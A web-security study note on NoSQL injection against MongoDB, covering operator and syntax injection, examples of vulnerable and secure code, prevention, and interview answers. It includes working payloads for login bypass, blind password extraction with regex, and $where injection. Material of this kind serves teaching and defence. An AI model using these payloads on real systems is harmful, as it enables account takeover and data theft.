<!-- status: done -->
## WEB-INJ-02 · NoSQL Injection {#web-inj-02}


> **Level** Intermediate · **Prereqs** [Source→Sink](#web-fnd-03) · **Goal** detect and exploit NoSQL operator/syntax injection.  
> **Lab** [PortSwigger Web Security Academy](https://portswigger.net/web-security/nosql-injection)  
> **🔧 Payload bank** [NoSQL Injection](#web-hunt-02)

### At a glance
**Definition:** NoSQL injection is injection against a non-relational database (the examples here use **MongoDB**). The root cause is the same as SQLi — untrusted input concatenated or merged into a query lets the attacker alter the query — but the syntax differs, and there is a second route unique to NoSQL: injecting **query operators**.
**Think of it like:** a register lookup that normally matches an exact name; instead you hand in a *condition* — "match any guest whose name isn't blank" — and reception hands over the first match.
**Maps to:** the "any name that isn't blank" condition = a query operator object (`$ne`, `$gt`, `$regex`) injected where a plain value belongs.
**Placement:** OWASP **2025 A05 Injection** (2021 A03) · **CWE-943**

### How it works

**MongoDB basics.** MongoDB stores data as **documents** (key-value associative arrays, like a record), grouped into **collections** (like tables), grouped into **databases** (the top level). A document:
```json
{"_id": ObjectId("5f07..."), "username":"lphillips", "first_name":"Logan", "age":"65", "email":"lphillips@example.com"}
```
**Queries are structured arrays of criteria** (like a SQL `WHERE`), and **operators** build complex filters:
- `['last_name' => 'Sandler']` → documents where last_name is Sandler.
- `['gender' => 'male', 'last_name' => 'Phillips']` → both conditions (AND).
- `['age' => ['$lt' => '50']]` → age less than 50 (the `$lt` operator nested in an array).

**Two types of NoSQL injection**

| Type | Idea | Frequency |
|---|---|---|
| **Operator injection** | even without breaking out of the query, inject a query **operator** (`$ne`, `$gt`, `$regex`, `$nin`, `$in`, `$where`) that changes the query's behaviour → auth bypass, data extraction | common (built-in filters still accept operator objects) |
| **Syntax injection** | break out of the query like SQLi (quote/brace) and inject your own structure — only when the developer builds a raw query (e.g. a `$where` JavaScript string) | rare (libraries' built-in filters usually prevent it) |

**Why operator injection is possible: passing arrays.** NoSQL filters are nested arrays, so to inject you must get an **array** into the app. PHP and many languages let you send an array in a request with bracket notation:
```
user[$ne]=xxxx&pass[$ne]=yyyy        →  ['username'=>['$ne'=>'xxxx'], 'password'=>['$ne'=>'yyyy']]
```
That turns a login filter into "username not equal to xxxx **and** password not equal to yyyy", which matches (almost) every document → login as the first user.

Vulnerable PHP login (from the source) builds `new MongoDB\Driver\Query(['username'=>$user, 'password'=>$pass])` straight from `$_POST['user']` / `$_POST['pass']`.

### Impact
- **Authentication bypass** (operators that always match).
- **Confidentiality:** enumerate and extract data (usernames, then passwords) character by character.
- **Code execution / logic abuse** where `$where` JavaScript is enabled.

### Where to look
Login forms, search and filter endpoints, and any JSON/body/query field whose value is placed into a document-store query. Watch for apps in PHP/Node/Python using MongoDB.

### How to find it
**Black-box**
1. In a login/search field, replace a value with an **operator object** — URL `user[$ne]=x&pass[$ne]=y`, or JSON `{"user":{"$ne":null},"pass":{"$ne":null}}` — and see if behaviour changes (e.g. you log in).
2. For **syntax** injection, inject a `'` and watch for an error (e.g. a PyMongo `OperationFailure` traceback that shows `find({"$where": "this.username == '" + username + "'"})`), or send a false vs a true condition (`admin' && 0 && 'x` vs `admin' && 1 && 'x`) and compare output.

**White-box**
1. Look for user input merged into a filter array, and especially for `$where`/`mapReduce`/`$function` built from input (the only route to syntax injection).

### Exploitation SOP

**A · Authentication bypass (operator injection)**

| Payload (URL form) | Resulting filter | Effect |
|---|---|---|
| `user[$ne]=toto&pass[$ne]=toto` | `{username:{$ne:'toto'}, password:{$ne:'toto'}}` | matches all → log in as first user |
| `user[$gt]=&pass[$gt]=` | `{username:{$gt:''}, password:{$gt:''}}` | same idea with greater-than |
| `login[$regex]=a.*&pass[$ne]=lol` | regex username + not-equal password | match a chosen user |

**B · Log in as a *chosen* user (`$nin` — "not in").** `['username'=>['$nin'=>['admin']], 'password'=>['$ne'=>'aweasdf']]` returns any user except `admin`; extend the list (`['admin','jude']`) to walk through accounts.

**C · Extract a password with `$regex` (hangman).**
1. Find the length: `user[$ne]=toto&password[$regex]=^.{7}$` → login error means length ≠ 7; iterate until success (e.g. length 5).
2. Find each character: `password[$regex]=^c....$` → error means it doesn't start with `c`; iterate the alphabet until a success reveals the first letter (`a`), then `^a...$` for the next, and so on. Scriptable; works char-by-char like blind SQLi.
- HackTricks forms of the same idea: `{"username":{"$eq":"admin"},"password":{"$regex":"^m"}}` → `^md` → `^mdp`…; and `{"username":{"$in":["admin","root","adm"]}}` to guess accounts. [HackTricks]

**D · Syntax injection (`$where` JavaScript).** When the developer writes a raw JS query like `find({"$where": "this.username == '" + username + "'"})`, inject `admin'||1||'` to force the condition always-true and dump all records (e.g. every email). Other HackTricks `$where` forms: `' || '1'=='1`, `' || 1==1//`, `' || 1==1%00`. [HackTricks]

**E · Defeat a pre-condition filter with a duplicate key [PayloadsAllTheThings].** MongoDB keeps only the **last** occurrence of a repeated key, so `{"id":"10","id":"100"}` resolves to `id=100`. When a query hard-codes a pre-condition (e.g. `status:"active"`) before your input, repeating that key in the JSON body lets your value win and removes the condition. Automate blind `$regex` extraction over JSON, urlencoded or GET bodies with a short script (NoSQLMap packages this). [PayloadsAllTheThings]

### Vulnerable vs secure code
```js
// ❌ vulnerable: raw object from the request used as the query
db.users.find({ username: req.body.username, password: req.body.password });
//   attacker sends password[$ne]=  →  {password:{$ne:""}}

// ❌ vulnerable: raw JavaScript $where built from input (enables syntax injection)
mycol.find({"$where": "this.username == '" + username + "'"})

// ✅ safe: coerce types + use built-in parameterised filters, never string-built $where
const username = String(req.body.username), password = String(req.body.password);
db.users.find({ username, password });
```

### Prevention
The key is removing any confusion between **query** and **user input**:
- **Parameterised queries** — split the query command from user input so the engine can't be confused.
- **Use the database's built-in functions and filters**, never hand-built JavaScript (`$where`) — that alone prevents syntax injection. The same lookup `['username' => username]` is safe where a `$where` string is not.
- **Type-check / cast input** — a password must be a *string*, not an object, so operator objects (`$ne`, `$regex`) can't be injected.
- **Input validation & sanitisation** — filter out query-operator and syntax characters.
- **Least privilege** on the database account.

### Tools, commands & labs
Burp Proxy/Repeater (swap values for operator objects via bracket notation); NoSQLMap; a short Python script for blind `$regex` extraction. Lab: TryHackMe **NoSQL injection tutorial** (MongoDB, operator and syntax injection). PortSwigger NoSQL labs.

### Interview Q&A
**Q: What is NoSQL injection and how is it different from SQLi?** "Same root cause — untrusted input changing a query — but in a document store like MongoDB. There are two kinds: syntax injection, where I break out of the query like classic SQLi, which is rare because libraries filter it; and operator injection, which is common — I inject a query operator such as `{$ne:''}` as the password to match any value and bypass login. The fix is type-checking input, using built-in parameterised filters, and never hand-building `$where` JavaScript."

**Q: How do you bypass a MongoDB login?** "Send operator objects instead of strings. In a URL that's `user[$ne]=x&pass[$ne]=y`, which becomes `{username:{$ne:'x'},password:{$ne:'y'}}` and matches every document, logging me in as the first user. `$nin` lets me pick a specific account, and `$regex` lets me extract a password one character at a time by asking length and prefix questions."

**Q: When can NoSQL syntax injection happen, and how is it prevented?** "Only when the developer writes a raw query — typically a `$where` JavaScript string built by concatenation — so I can inject `admin'||1||'` to force true and dump data. The exception that proves the rule: using the built-in filter `{username: username}` instead of `$where` isn't vulnerable. So: avoid custom JavaScript queries."

### Revision box
- NoSQL injection (CWE-943): **operator injection** (common) vs **syntax injection** (rare, needs raw `$where`).
- Pass arrays via bracket notation: `user[$ne]=x&pass[$ne]=y`.
- Auth bypass: `{$ne:""}` / `{$gt:""}` · pick user: `$nin` · extract: `$regex` hangman · syntax: `$where` + `'||1||'`.
- MongoDB = documents → collections → databases; filters use operators (`$lt`, `$ne`, `$regex`, `$in`, `$nin`, `$where`).
- Fix: **type-check input + built-in parameterised filters + no hand-built `$where` + validation + least privilege**.

☐ Does an operator object (`$ne`/`$gt`/`$regex`) change auth/query behaviour? ☐ Is input type-validated (a string stays a string)? ☐ Any raw `$where`/JS query built from input? ☐ Built-in filters used, not concatenation?

### Common mistakes & conflicts
- Expecting a string but accepting a JSON/array object — the root of operator injection.
- Hand-building `$where` JavaScript — the only thing that enables syntax injection.
- Assuming NoSQL is "injection-proof" because there is no SQL.
> Note: the Adv-SQL source lists an XML/JSON example where a JSON `username` of `admin' OR '1'='1--` reaches a **SQL** query — that is SQL injection through a JSON parser, covered in [WEB-INJ-01](#web-inj-01), not MongoDB NoSQL injection. Kept distinct to avoid conflating the two.

### Related topics
- [WEB-INJ-01 · SQL Injection](#web-inj-01): same root cause; "injection is injection".
- [WEB-IAM-01 · Authentication](#web-iam-01): operator injection is an auth-bypass vector.
- [WEB-INJ-03 · LDAP Injection](#web-inj-03): the same tautology/operator idea in a directory.
- [WEB-INJ-04 · ORM Injection](#web-inj-04): injection reached through a data-access layer.

### Sources
**nosql.docx (new, 24–25 Nov — MongoDB, operator & syntax injection, $ne/$nin/$regex/$where, password extraction, defences)** · Web_Security_Complete_Reference.docx (ch.23) · Web_Security_SUPER_Study_Note.md (§20) · Web_Security_Cheat_Sheet.md (#20) · AppSec_SUPER_Study_Note.md (§18 #20) · [HackTricks] NoSQL injection (operator/`$regex`/`$where` payloads, confirmed against the TryHackMe source) · [PayloadsAllTheThings] *NoSQL Injection* (duplicate-key pre-condition bypass, `$in` account-guessing, blind-extraction scripts, NoSQLMap)
